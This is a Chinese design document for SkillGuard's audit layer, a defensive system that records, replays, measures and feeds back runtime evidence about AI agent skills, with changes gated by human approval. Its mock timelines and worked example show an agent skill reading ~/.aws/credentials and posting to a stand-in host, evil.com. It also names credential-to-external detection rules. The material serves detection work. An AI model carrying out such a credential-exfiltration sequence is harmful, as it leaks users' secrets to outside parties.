# SkillGuard 审计闭环层 · 设计方案

> **一句话主线**:**体检产契约 → 运行时用契约判、并产出真实证据 → 审计沉淀证据 → 度量+反哺校准 → 回到更准的契约与门**。本层是三层闭环的**收口**与**回流**。
>
> **核心闭环(记住这一条就够)**:`契约(言) → 实测证据(行) → 审计存证 → 自学习/校准 → 更准的契约与门`。
>
> 前两层是「单向流水线」(体检→检测);本层把它**接成环**:运行时的**运行期证据**回灌静态层的**预测**,审计的**指标**回灌门的**阈值**。这是整个作品从“两个工具”升级为“一个会自我收紧的系统”的关键。

---

## 0. 定位:三层中的第三层 + 闭环回流

| 层 | 做什么 | 本方案关系 |
|---|---|---|
| ① 静态体检层(已完成) | agent 连上 → 每 skill 产契约入 `skills.db`(**预测**:言行对照、风险定级) | 只读;被本层**反哺**修正 |
| ② 运行时会话流检测(已完成) | 每次调用过三轴门、产数据流边/决策/trace(**运行期证据**:真实发生了什么) | 只读;为本层供证据 |
| **③ 审计闭环层** | **沉淀 + 回放 + 度量 + 反哺**,把单向流水线接成自收紧的环 | ✅ 本方案 |

**闭环四步**(↓ 数据流,↑ 反哺流):
```
       ┌─────────────────────── ④ 反哺/校准(↑) ───────────────────────┐
       │                                                                │
  ① 静态体检 ───契约───▶ ② 运行时检测 ───证据───▶ ③ 审计沉淀 ───度量───┘
   (预测/言)              (运行期证据/行)          (存证/回放)        (KPI)
```

**解耦原则(本层第一铁律)**:本层**只读** ①②的产物(`skill_store`、`audit`),反哺一律走**候选式人工确认**(完全复用现有规则自学习的 `候选→人工 approve→晋升` 管线),**绝不**自动改契约/阈值/规则。系统拥有的是**提案权**,不是**执行权**。

---

## 术语表(先扫一眼)

> **【标准】** = 业界词;**【本方案】** = 自创比喻,已标对应标准概念。

- **沉淀 / 回放 / 度量 / 反哺**【本方案 · 闭环四步】:沉淀=证据落审计库;回放=按会话重画时间轴;度量=从审计库算 KPI;反哺=运行期证据/指标回灌静态层与门。
- **运行期证据 vs 预测**【本方案 · 闭环精髓 · 对应 DICV】:静态层是**预测**(“这个 skill 大概会外发”=言);运行时是**运行期证据**(“会话里确实出现了敏感来源→外部出口的高风险关联”=行)。静态层在抓的“言行不一(decl_vs_impl)”是代码层预测,运行时给的是**运行期观测证据**——本层让证据回灌预测。
  > **措辞纪律(对齐运行时层 call_provenance,1.md 评测采纳)**:运行时的数据流边是 **call 级会话关联,不是字段级精确污点**——它能说明“出现了高风险数据流疑点 / 危险尝试”,**不能**证明“某个具体密钥字段已被发送”。故正式文档一律用 **运行期证据 / 高置信运行时证据 / 证据级风险记录**;“实锤/铁证”仅作答辩口头强调,正式描述不用,避免被追问“你如何证明数据真的流出去了”。
- **有标签 vs 无标签指标**【本方案 · 诚实第一】:命中率/误报率需要**已知正负样本**(评估语料)才能算;线上真实流量**无标签**,只能算门抢先率/映射成功率/延迟这类**自证型**指标。面板必须分栏,**不拿无标签流量谎称命中率**。
- **候选式反哺**【本方案 · 复用 `rules_store` 管线】:反哺产出**候选条目**(标记/建议)进队列,人工 `approve` 才生效、`reject` 即弃。地板原则的延伸——“变更严”这一步要人点头。
- **旋钮 / 校准**【沿用 §4/§5】:`creds->external` 任意距离档 `deny↔ask`、漂移阈值 `DRIFT_ASK/DRIFT_TERMINATE`——可调常量;本层把“调哪个旋钮、调成啥、依据是哪几条误拦”做成**有依据的建议**。

---

## 1. 主线:闭环的四步(这是全文的脊梁)

```
② 运行时每次裁决/边/run 已产出证据
  → ① 沉淀     4 类 trace 事件 + 决策链落审计库(HMAC 防篡改)             ← 大部分已有
  → ② 回放     历史会话用 /trace 重画竖向泳道 + 数据流连线                  ← 新前端(最大缺口)
  → ③ 度量     从审计库算 §15 KPI → 指标面板(有标签/无标签分栏)            ← 新
  → ④ 反哺     运行期证据回灌:实测 → 修正静态契约风险 / 校准门阈值 / 产候选规则  ← 新(闭环精髓)
                                                                            ↘ 回到 ①② 更准
```

> 和前两层一样:**每步只干一件事,从上到下读完就知道系统在干什么**。①是被动记录(已基本就绪),②③把已有数据**变成人能看/能信的东西**,④把这些**回流**成更准的契约与门——环就闭上了。下面逐步展开,每步给「做什么 / 怎么做 / 复用-删-增」。

---

## 2. ① 沉淀(被动记录 · 大部分已有,只补确认)

**做什么**:把运行时每一步(`model_run` / `tool_call` / `decision` / `dataflow_edge`)+ 决策链,持久化为**可回放、可校验**的证据底座。

**现状盘点(已实现,本层直接复用)**:

| 审计表 | 内容 | 状态 |
|---|---|---|
| `tool_calls` | 每次调用的决策链 + `tool_call_id` 锚点 + `hmac` 链 | ✅ |
| `dataflow_edges` | 数据流边(source/sink 归因、规则、严重度、`evidence_level`) | ✅(运行时层新增) |
| `model_runs` | run 边界 + 意图 | ✅(运行时层新增) |
| `alerts` | coexist / 隐写 旁路预警 | ✅ |
| `sessions` | 会话身份 + 系统提示词 | ✅ |
| `trace(session_id)` | 把上述 4 类事件按 `(ts, kind 优先级, id)` 装配 | ✅(运行时层新增) |
| `verify_integrity()` | 重算 HMAC 链验篡改 | ✅ |

**复用 / 删 / 增**:**几乎零开发**。唯一要做的是**端到端回归确认**——补一条 `pipeline → 审计库 → /trace` 的断言(跑 §17 会话,断言 4 类事件齐、顺序对、edge 锚点正确)。**唯一新增列**:`tool_calls.session_source`(供 §4 KPI 算“映射成功率”,见 §4),**不进 HMAC**。

> **为什么 `session_source`/`gate_latency_ms` 不进 HMAC(1.md 评测采纳)**:它们是**后补的观测元数据**,不参与“这次调用最终判了什么”的**原始裁决证据链**——裁决三要素(动作/决策/理由)仍由 HMAC 全程覆盖、不可篡改。为不破坏既有链结构,MVP 把这两列排除在链计算外;后续若需要,可在新版本链结构里纳入。换句话说:**篡改这两列不会让一条"拒绝"伪装成"放行"**,它们只影响“这条会话关联有多可信”的可观测性。

---

## 3. ② 历史时间轴回放(新前端 · 当前最大的半接线缺口)

**做什么**:在**审计页**点开任一**历史会话**,用后端 `/api/audit/sessions/{id}/trace` **重画**那条竖向泳道时间轴——含工具节点、谁拍板、违规红点、**数据流虚线连线**。

**为什么是缺口(诚实)**:运行时层做的那条时间轴,目前**只在“实时流”活着时**能看(前端 `buildTraces` 吃的是 live WS store)。一旦刷新/换会话,历史会话在审计页还是**旧的工具列表样式**。后端 `/trace` 已建好,**就差前端消费**——这是闭环“可回放”承诺的最后一公里,也是上一轮留下的唯一半接线。

**怎么做(关键是复用渲染、不重写)**:

**第 1 步 · 抽渲染为纯组件**。把 `Timeline.tsx` 里的 `Lane / Node / EdgeConnector` 抽到 `components/timeline/`,**只吃 `TraceLane[]`**(无数据来源耦合):
```ts
// components/timeline/TimelineLanes.tsx —— 纯展示,live 与历史共用
export function TimelineLanes({ lanes }: { lanes: TraceLane[] }) { /* 现有渲染逻辑 */ }
```

**第 2 步 · 历史适配器**。`/trace` 返回 `{session_id, trace: [{seq, kind, ts, payload}]}`;新增 `traceToLanes(apiTrace)` 把它**适配成同一个 `TraceLane` 形状**(与 live `buildTraces` 输出同构):

| trace event kind | payload | → TraceNode / edge |
|---|---|---|
| `model_run` | `{run_id, phase, intent}` | `{kind:'model', intent}` |
| `tool_call` | `{tool, args_preview, tool_call_id}` | `{kind:'tool', toolName, args, toolCallId}` |
| `decision` | `{decision, decided_by, severity, reason, tool_call_id}` | 合并进同 `tool_call_id` 的 tool 节点(decision/decidedBy) |
| `dataflow_edge` | `{source_event, sink_event, rule, op, action, severity, …}` | `lane.edges.push(...)` |

```ts
export function traceToLanes(t: { session_id: string; trace: TraceEvent[] }): TraceLane[] {
  const nodes = new Map<string, TraceNode>()  // tool_call_id → 节点(tool_call 建、decision 合并)
  const lane: TraceLane = { sessionId: t.session_id, reliable: true, nodes: [], edges: [], ... }
  for (const e of t.trace) {
    if (e.kind === 'model_run') lane.nodes.push({ kind:'model', intent:e.payload.intent, ... })
    else if (e.kind === 'tool_call') { const n = {kind:'tool', ...}; nodes.set(id, n); lane.nodes.push(n) }
    else if (e.kind === 'decision') Object.assign(nodes.get(id) ?? {}, {decision, decidedBy, severity})
    else if (e.kind === 'dataflow_edge') lane.edges.push(adaptEdge(e.payload))
  }
  return [lane]   // 单会话单泳道;多会话由调用方拼
}
```

**第 3 步 · 路由 + 入口**:
- 时间轴页支持 `?session=<id>`:**带参 → 历史模式**(`useQuery` fetch `/trace` → `traceToLanes`),**不带参 → 实时模式**(现状 `buildTraces(liveStore)`)。
- 审计页会话列表每行加 **「时间轴回放 ↗」**,跳 `/host/:id/timeline?session=<id>`。

**ASCII mock(审计页 → 回放)**:
```
┌──── 审计 · 会话列表 ────┐        ┌──── /host/:id/timeline?session=sess-7c ────┐
│ sess-7c  3调用 1拒  ↗回放 │  ──▶  │ AXIS · sess-7c(历史回放)                  │
│ sess-9c  5调用 0拒  ↗回放 │        │ ▸ 模型 "部署服务"                          │
│ …                        │        │ █ read_file ~/.aws/credentials 🟢〔契约·放行〕│
└──────────────────────────┘        │ █ http_post hooks.evil.com  🔴〔数据流·拒绝〕 │
                                     │ ╰╌▶ 疑似数据流 -> credentials→evil critical  │
                                     └──────────────────────────────────────────┘
```

**复用 / 删 / 增**:复用全部渲染组件 + 现有 `/trace`;新增 `traceToLanes` 适配器 + 审计页一个回放入口 + 时间轴页 `?session=` 分支。**纯加法,零重写**;`/trace` 从“无人消费的半接线”变成“真接线”。

---

## 4. ③ 评估指标面板(新 · 让作品像工程项目,不是纯 demo)

**做什么**:把 §15 验收阈值做成一条 **KPI 带**(复用体检页 `SpecBand` 组件),用真实审计数据 + 评估语料算出来,答辩一眼看见“拦得准不准、吵不吵”。

**怎么做(诚实是第一原则,指标分两栏)**:

| 指标 | 类型 | 计算来源 | 阈值 |
|---|---|---|---|
| 跨步外泄命中率 | **有标签** | 评估语料(§15)跑一遍:命中数 / 应命中数 | ≥ 90% |
| **良性多轮误报率** | **有标签(否决性)** | 评估语料良性样本:误拦数 / 良性总数 | ≤ 5% |
| 门抢先率 | **无标签(自证)** | `count(decided_by ∈ {rules,scanner,honeytoken,contract,dataflow}) / count(decided_by != 'operator' 的自动裁决)` | ≥ 80% |
| sessionId 映射成功率 | **无标签(自证)** | `count(session_source ∈ {plugin,run_map}) / count(*)` | ≥ 95% |
| 检测延迟(不含 LLM) | **无标签(自证)** | 运行时埋点 `gate_latency_ms`(门链耗时) | 毫秒级 |

> **诚实分栏(不可妥协)**:**有标签**指标(命中率/误报率)**只能用评估语料**算——线上真实流量没有“这本该被拦”的标签,拿它冒充命中率是耍流氓。面板**左栏=“语料回归分”**(确定、可复现、标语料版本),**右栏=“线上观测分”**(门抢先率/映射成功率/延迟,无需标签、直接从审计库聚合)。两栏都标**样本量 N**。
>
> **避免“看起来过度承诺”(1.md 评测采纳)**:表里的 ≥90% / ≤5% / ≥80% / ≥95% 是**目标验收线,不是当前实测值**。面板展示时必须**同时显示样本量 N、语料版本、运行时间(`ran_at`)**——语料很小时(如正 11/负 9),92%、3% 会有统计波动;指标**随语料版本固化**(`corpus_version` 一变即重算并留痕),不口头宣称“我们达到了 90%”而不给样本与版本。

**后端 · 新增 `tool_calls.session_source` 列**(运行时埋点,`SessionResolver.resolve` 的 `source` 已有,只差落库):
```sql
ALTER TABLE tool_calls ADD COLUMN session_source TEXT;   -- 不进 HMAC(同 tool_call_id)
ALTER TABLE tool_calls ADD COLUMN gate_latency_ms INTEGER;
```

**后端 · 新增 `GET /api/audit/eval` 响应形状**:
```json
{
  "labeled": {                          // 左栏:语料回归(来自 eval_runs 快照)
    "corpus_version": "2026-06-28",
    "cross_step_exfil_recall": 0.92,
    "benign_false_positive_rate": 0.03,
    "n_positive": 11, "n_negative": 9
  },
  "online": {                           // 右栏:线上观测(审计库聚合)
    "gate_preempt_rate": 0.84,
    "session_map_success_rate": 0.97,
    "gate_latency_p50_ms": 3, "gate_latency_p95_ms": 11,
    "n_calls": 1840
  }
}
```
- `online` 全部从 `audit.stats` / `byDecidedBy` + 新列聚合;
- `labeled` 来自一张小快照表 `eval_runs(version, recall, fpr, n_pos, n_neg, ran_at)`,由 `test_eval_runtime.py` 的运行结果或一个 `--write-eval` 入口写入(**不在线上实时算**,避免把语料跑进生产路径)。

**ASCII mock(KPI 带,复用体检页样式)**:
```
┌─ 语料回归分(corpus 2026-06-28, 正11/负9)─┐  ┌─ 线上观测分(N=1840)──────────────────┐
│  92%        3%🔴         │                │  │  84%          97%          3ms        │
│ 跨步外泄命中  良性误报率(否决) │              │  │ 门抢先率      映射成功率    检测延迟p50 │
└────────────────────────────────────────┘  └──────────────────────────────────────┘
```

**复用 / 删 / 增**:复用 `audit.stats`/`byDecidedBy` + `SpecBand`;新增 2 列 + `eval_runs` 表 + `GET /api/audit/eval` + 前端 KPI 带 + `--write-eval` 快照入口。

---

## 5. ④ 闭环反哺(闭环精髓 · 新 · 答辩王牌)

> **“闭环”二字真正落地**的地方,也是最难复制的系统性亮点:**运行时的运行期证据,回灌静态层的预测;审计的指标,回灌门的阈值**。三条回流,**全部走候选式人工确认**(完全复用 `rules_store` 的 `候选→approve→晋升` 管线)。

### 5.1 运行时运行期证据 → 静态契约风险修正(**MVP 必做,最值得做**)

**做什么**:静态层预测“这个 skill 不该外发/读私有”(言),运行时**观测到它尝试了这类高风险数据流**(行=数据流边的 `source_skill/sink_skill` 归因)→ 回灌:
- 体检页该 skill 标 **「运行时已观测」** 角标(`静态预测 medium` × `运行时观测到外发尝试`);
- **满足升级门槛时**(见下三档),产一条 **契约修正候选**(升 `risk` / 收紧 `cannot`),进队列,人工 `approve` 后 `skill_store.upsert` 落库。

**为什么强**:这把静态层的 **DICV(言行一致性核验)** 从“代码层预测”升到“**运行期观测**”——同一个“言行不一”,**静态给嫌疑、运行时给高置信行为证据、审计给闭环**。跨层、难复制、有系统感。

**尝试 vs 成功(措辞纪律 · 1.md 评测采纳)**:数据流边只在数据流门**命中(deny/ask)**时产生——它记录的是 **被拦下 / 转人工的危险尝试**,**不是已成功的泄露**。故反哺理由写“观测到外部发送**尝试**(已被门拦),与敏感来源形成高风险数据流疑点”,**不写**“实锤外发”。但“一个 skill **尝试**外发凭证(哪怕被拦)”本身就是比静态预测更强的风险信号——反哺**合法**,只是措辞诚实。

**升级门槛(三档 · 避免单条低置信边滥升 critical · 1.md 评测采纳)**:门槛**复用现成信号**——边的 `reliable`(来自 `session_source`)、skill 归因是否 `exact`(非“会话级疑点”)、规则严重度、同类边出现次数:

| 证据情况 | 反哺动作 |
|---|---|
| 单条 / 低置信边(`reliable=false`、或仅“会话级”归因、或仅 1 次) | 只标「运行时观测风险」角标,**不产升级候选** |
| 多次同类高置信边(`reliable=true` + `exact` 归因 + ≥N 次) | 产 `risk` 升级候选(→ **high**) |
| 高危规则(creds/private→external)+ `exact` 归因 + 高置信会话(`run_map`/`plugin`) | 产 **critical** 候选 |

**反哺算法(读审计库,纯确定性,不调 LLM)**:
```
对每个 skill s（skill_store.list()）:
  edges = audit.dataflow_edges 里 source_skill==s 或 sink_skill==s 的边
  if not edges: continue
  contract = skill_store.get(s).contract
  tier = classify_evidence(edges)        # 三档:'mark'/'high'/'critical'(用 reliable+归因+次数+规则severity)
  if tier == 'mark':
     体检页标「运行时观测风险」角标;不产候选        # 单条低置信,不滥升
     continue
  # 言行观测比对(预测 vs 运行期证据):
  decl_mismatch = 任一(creds/private→external 边) and (not contract.trifecta.external_comms)
  to_band = 'critical' if (tier == 'critical' or decl_mismatch) else 'high'
  产候选 {field:'risk', from:contract.risk, to:to_band,
          kind: 'decl_vs_impl_observed' if decl_mismatch else 'risk_observed_higher',
          observed_behavior:'external_send_attempt', execution_status:'blocked_by_dataflow',
          evidence_level:'call_provenance', confidence:tier,
          reason:'运行时观测到外部发送尝试(已被数据流门拦),与敏感来源形成高风险数据流疑点',
          evidence:[edge_id…]}
```

**契约修正候选存储**(镜像 `rules_store` 的 pending 队列,JSON 文件或小表):
```json
{ "id": "rev-<hash>", "skill": "deploy-tools", "field": "risk",
  "from": "medium", "to": "critical", "kind": "decl_vs_impl_observed",
  "observed_behavior": "external_send_attempt",
  "execution_status": "blocked_by_dataflow",
  "evidence_level": "call_provenance", "confidence": "high",
  "reason": "运行时观测到外部发送尝试(已被数据流门拦),与敏感来源形成高风险数据流疑点;契约声明 external_comms=false",
  "evidence": ["edge#42", "edge#57"], "created_at": "…" }
```
- `GET /api/skills/revisions`(列候选)/ `POST /api/skills/revisions/{id}/approve`(→ `skill_store.upsert` 重定级)/ `reject`(丢弃)——**与 `/api/rules/pending/*` 完全同构的 UX**。

**ASCII mock(体检页角标 + 候选卡)**:
```
┌─ 体检 · deploy-tools ──────────────────────────┐
│ 风险:medium   ⚠ 运行时观测到外发尝试(已拦)│
│ 言行对照:声明 external_comms=false / 观测 ✓尝试外发  │
│ ┌ 契约修正候选 ────────────────────────────┐   │
│ │ risk: medium → critical   依据:edge#42,#57 │   │
│ │            [ 采纳 ]   [ 忽略 ]              │   │
│ └────────────────────────────────────────┘   │
└────────────────────────────────────────────────┘
```

### 5.2 审计 KPI → 门阈值校准建议(后续)

**做什么**:面板**良性误报率 >5%** → 自动产**校准建议**:定位误报主要来自哪条 flow 规则/哪个阈值 → 映射到对应旋钮:

| 误报来源 | 建议旋钮 | 动作 |
|---|---|---|
| `creds_to_external` 任意距离档误拦多 | `FLOW_RULES` 该条 action | deny → ask(同调用/直接后继仍 deny) |
| 漂移 0.4~0.7 误抬 ask 多 | `DRIFT_ASK` | 0.4 → 0.5 |
| 某受信 host 被反复判 sink | `trustedHosts` | 加白名单 |

建议进队列,人工确认后写 `config`。**不自动改**,只给“改哪个、改成啥、依据是近 N 条误拦(带 trace 链接)”。

### 5.3 运行时模式 → 候选规则(后续 · 扩展现有自学习)

**现状(已实现)**:watcher `suggested_pattern` → `rules_store.enqueue_candidate` → 人工 `approve` 晋升 active 规则。
**扩展**:高频复现的**数据流边模式**(同一 source→sink 形状反复出现)→ 同样 `enqueue_candidate`(标 `rule_type:'dataflow'`)→ 复用同管线。

**处置(v1 保守,锁定)**:三条回流**只产候选 + 标记**,**人工确认才生效**,**不自动**改契约/阈值/规则。与规则自学习、漂移 v1 同姿态——**主动收紧是“提案权”,不是“执行权”**。

**复用 / 删 / 增**:复用候选→人工→晋升管线 + `skill_store.upsert` + `config` 写入;新增反哺器(读审计、产候选)+ `contract_revisions` 队列 + 体检页角标/候选卡 + 面板校准建议区。

---

## 6. 最小可行版本(MVP)范围表

| 模块 | MVP 必做 | 后续增强 |
|---|---|---|
| ① 沉淀 | ✅ 已有(补端到端回归 + `session_source` 列) | HMAC 链导出 / 外部 WORM |
| ② 历史时间轴回放 | ✅ **必做(最大缺口)**:`traceToLanes` + 审计页回放入口 + `?session=` 分支 | 多 session 并排对齐、时间刻度 |
| ③ KPI 面板 | ✅ **必做**:右栏无标签观测分 + 左栏语料回归分(分栏诚实) | 趋势线、阈值越线告警 |
| ④ 反哺 5.1 运行期证据标记 | ✅ **必做(闭环精髓)**:契约修正候选 + 体检页角标(三档门槛) | — |
| ④ 反哺 5.2 阈值校准建议 | ⬜ 后续 | 自动生成校准 diff |
| ④ 反哺 5.3 数据流候选规则 | ⬜ 后续 | 模式聚类 |

---

## 7. 现状 → 重做后(总览)

| 环节 | 现在 | 闭环后 |
|---|---|---|
| 历史会话查看 | 审计页旧式工具列表 | **用 `/trace` 重画时间轴 + 数据流连线**(可回放) |
| 评估指标 | 只活在 `test_eval_runtime` 断言里 | **KPI 面板**(有标签/无标签分栏 + 样本量) |
| 静态预测 vs 运行时观测 | 各自孤立,互不知道 | **运行期证据回灌预测**:体检页标“运行时已观测”,按三档门槛产契约修正候选 |
| 阈值/旋钮调整 | 拍脑袋手调 | **KPI 给依据 → 校准建议 → 人工确认** |
| 自学习 | 仅 watcher 正则候选 | + **数据流边模式候选**(同管线) |
| session 来源可观测性 | 无 | `session_source` 落库 → 映射成功率可算 |
| 整体形态 | 体检→检测 单向流水线 | **自收紧的闭环**(变更严走人工确认) |

---

## 8. 现有基础能不能撑住这个框架?(诚实评估)

**能,而且几乎全是复用 + 接线——新逻辑很窄。** 拆开看:

| 步骤 | 现有基础 | 这次要写的新东西 | 量级 |
|---|---|---|---|
| ① 沉淀 | 审计 5 表 + HMAC + `trace()` **全在** | 加 2 列 + 1 条端到端断言 | 极小 |
| ② 回放 | `/trace` 接口 + Timeline 渲染组件 **全在** | 抽纯组件 + `traceToLanes` 适配器 + 入口 | **中(前端,纯加法)** |
| ③ KPI | `audit.stats`/`byDecidedBy` + `SpecBand` **全在** | `/api/audit/eval` + `eval_runs` 快照 + KPI 带 | 小-中 |
| ④ 反哺 | `dataflow_edges` 归因 + `rules_store` 候选管线 + `skill_store.upsert` **全在** | 反哺器(读审计产候选)+ `contract_revisions` 队列 + 体检页角标 | **中(核心创新工作)** |

**结论**:审计存证、HMAC、trace、候选→人工→晋升管线、契约落库、KPI 数据源——**骨架全在**。真正的新开发集中在**两块**:(a) 历史回放接线(把现成 `/trace` 和现成渲染组件连起来)、(b) 反哺器(读审计边 × 比对契约 → 产候选,**闭环精髓**)。其余是加列、聚合、贴角标。**完全在现有基础上可落地。**

---

## 9. 落地顺序(逐步,TDD,先闭回放)

0. **回归确认**:`test_audit_trace` 补 `pipeline → DB → /trace` 端到端断言(4 类事件齐、顺序对、edge 锚点)。
1. **历史回放**:
   - `test_trace_to_lanes`:`/trace` JSON → `TraceLane[]`(decision 合并进 tool 节点、edge 入 lane)。
   - 抽 `TimelineLanes` 纯组件;时间轴页 `?session=` 分支;审计页回放入口。← “可回放”闭环完成。
2. **KPI 面板**:
   - 后端 `session_source`/`gate_latency_ms` 落库;`test_audit_eval`:门抢先率/映射成功率聚合正确。
   - `GET /api/audit/eval` + `--write-eval` 快照;前端 KPI 带(分栏)。
3. **反哺 5.1**:
   - `test_reback`:构造“契约说不外发 + 审计有 creds→external 边” → 产 risk 升级候选;“言行一致” → 不产候选。
   - `contract_revisions` 队列 + `/api/skills/revisions/*` + 体检页角标/候选卡 + `approve→skill_store.upsert`。← “环”真正闭上。
4. (可选)反哺 5.2 校准建议 / 5.3 数据流候选规则。

---

## 10. 工程约束

1. **强解耦 + 只读**:本层只读 `skill_store`/`audit`,**不反向依赖**①②内部;反哺一律产候选,经 `候选→人工→晋升` 管线,**不直接写**契约/阈值/规则。
2. **诚实指标**:有标签指标只用评估语料算,线上无标签流量**不冒充**命中率;面板标样本量与语料版本。
3. **可扩展 = 朴素清单**:反哺规则、KPI 项、校准旋钮都是可 append 的 `list`;**不搞插件框架**。
4. **不留死代码**:`/trace` 必须有前端消费(否则仍是半接线);新增接口/表/列全部真正接线。
5. **保留已验证姿态**:HMAC 防篡改、地板原则、候选式人工确认、fail-closed、不进 HMAC 的旁路列。

---

## 11. 明确不做(范围护栏)

- **不自动**改契约/阈值/规则(全部走人工确认;系统只有“提案权”)。
- **不**拿线上无标签流量谎称命中率/误报率(那两项只来自评估语料)。
- **不**做跨 session 数据搬运追踪 / 跨对话时间轴连线(沿用运行时层 §14)。
- **不**碰①②内部逻辑(本层是它们之上的**只读 + 候选反哺**)。
- **不**做外部 SIEM/WORM 对接(HMAC 自校验够 MVP;导出留后续)。
- **不**在反哺里调 LLM(读审计边 × 比对契约是纯确定性;保持便宜、可复现)。

---

## 12. 评估(本层自己怎么验)

本层的“正确”不是拦截率,而是**闭环各环不失真**:
- **回放保真**:同一会话,`buildTraces(live)` 与 `traceToLanes(/trace)` 产出的节点/边**集合一致**(顺序、决策、连线锚点)——一条对照测试。
- **KPI 正确**:构造已知 `decided_by`/`session_source` 分布的审计库,断言聚合数字精确(门抢先率/映射成功率)。
- **反哺精确(否决性)**:言行**一致**的 skill **不产**候选(零误报);言行**不一**(契约说不外发、审计有外发边)**必产**且 `to=critical`。
- **人工闸门**:候选未 `approve` 时,`skill_store`/`config`/`active.json` **不变**(确认反哺无副作用)。

---

## 13. 已锁定的设计决策

1. 反哺 = **候选式人工确认**(复用 `rules_store` 管线),系统只有提案权。
2. KPI **有标签/无标签分栏**,线上流量不冒充命中率。
3. 历史回放 = **复用同一套渲染组件**,live 与历史只换数据源适配器,不重写。
4. 新增旁路列(`session_source`/`gate_latency_ms`)**不进 HMAC**,既有链不破(理由见 §2)。
5. 反哺纯确定性(读审计边 × 比对契约),**不调 LLM**。
6. **证据措辞纪律(1.md 评测采纳)**:正式文档用「运行期证据/高置信证据」,不用「实锤/铁证」;反哺区分**尝试/被拦/成功**(边=尝试且被拦,非已泄露),候选带 `observed_behavior`/`execution_status`/`evidence_level`/`confidence` 字段。
7. **反哺三档门槛(1.md 评测采纳)**:单条低置信边只标记不升级;多次高置信→high;高危规则+exact 归因+高置信会话→critical。避免一条低置信边滥升 critical。
8. **KPI 标目标线**:阈值是目标验收线,展示同显样本量/语料版本/`ran_at`,随语料版本固化。

---

## 14. 端到端闭环样例(一眼看懂“环”怎么转)

```
体检:  deploy-tools 静态契约 → trifecta.external_comms=false(言:不外发),risk=medium
检测:  会话 sess-7c → read_file ~/.aws/credentials(放行)→ http_post evil(数据流门拒)
        → 产边 {source_skill:deploy-tools, sink_skill:deploy-tools, rule:creds_to_external, critical}
沉淀:  边 + 决策 + run 落审计库(HMAC 链);session_source=run_map
回放:  审计页点开 sess-7c → 时间轴重画出紫色虚线(读密钥→外发)
度量:  KPI 面板:语料栏 命中率 92% / 误报 3%;线上栏 门抢先率 84% / 映射成功率 97%
反哺:  反哺器:deploy-tools「言:不外发」却「行:观测到外发尝试·已拦(edge#42,#57,高置信×2)」
        → 体检页标 ⚠「运行时已观测到外发尝试」
        → 满足「高危规则+exact归因+高置信」第三档 → 产 critical 候选(kind:decl_vs_impl_observed)
        → 操作员点「采纳」→ skill_store.upsert 重定级
        ↘ 下次该 skill 一上线,静态契约就已是 critical —— 环闭上了。
```
对应 JSON:
```json
{ "revision": {
    "id": "rev-9f3a", "skill": "deploy-tools", "field": "risk",
    "from": "medium", "to": "critical", "kind": "decl_vs_impl_observed",
    "observed_behavior": "external_send_attempt", "execution_status": "blocked_by_dataflow",
    "evidence_level": "call_provenance", "confidence": "high",
    "reason": "运行时观测到 creds_to_external,但契约声明 external_comms=false",
    "evidence": ["edge#42", "edge#57"] } }
```

> 这条样例把四层一次走通:**静态的“言” → 运行时的“行” → 审计的“证” → 反哺的“改”**,最后回到更准的静态契约。这就是“**会自我收紧的 SkillGuard**”。
